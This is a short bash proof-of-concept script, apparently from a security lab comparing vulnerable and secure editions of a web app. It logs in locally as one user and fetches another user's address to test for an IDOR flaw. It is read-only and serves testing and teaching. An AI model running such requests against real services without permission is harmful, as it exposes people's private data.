#!/usr/bin/env bash
# PoC #2/#4 — Broken Access Control / IDOR on GET /profile/<user_id>/address
# Succeeds on the vulnerable edition, fails on the secure edition.
# Read-only: changes no data. No restore needed.
set -u
BASE_URL="${BASE_URL:-http://127.0.0.1:5000}"
ATTACKER="${IDOR_ATTACKER:-giorgos}"   # user 15
PASS="${IDOR_PASS:-Student123!}"
VICTIM_ID="${IDOR_VICTIM_ID:-16}"      # maria
VICTIM_NEEDLE="${IDOR_VICTIM_NEEDLE:-Limassol}"
JAR="$(mktemp)"
trap 'rm -f "$JAR"' EXIT

echo "== PoC #2 Broken Access Control / IDOR =="
echo "Target: $BASE_URL/profile/$VICTIM_ID/address"

echo "[1] Logging in as ordinary user '$ATTACKER' ..."
curl -s -c "$JAR" "$BASE_URL/login" --data "username=$ATTACKER&password=$PASS" -o /dev/null

echo "[2] Requesting another user's address (id $VICTIM_ID) ..."
code="$(curl -s -o /tmp/idor_body.$$ -w '%{http_code}' -b "$JAR" "$BASE_URL/profile/$VICTIM_ID/address")"
body="$(cat /tmp/idor_body.$$ 2>/dev/null)"; rm -f /tmp/idor_body.$$
echo "    HTTP $code"

if [ "$code" = "200" ] && echo "$body" | grep -q "$VICTIM_NEEDLE"; then
  echo "RESULT: VULNERABLE — '$ATTACKER' read user $VICTIM_ID's address ('$VICTIM_NEEDLE' leaked)."
  exit 0
else
  echo "RESULT: NOT VULNERABLE — access denied / no leak (secure edition)."
  exit 1
fi
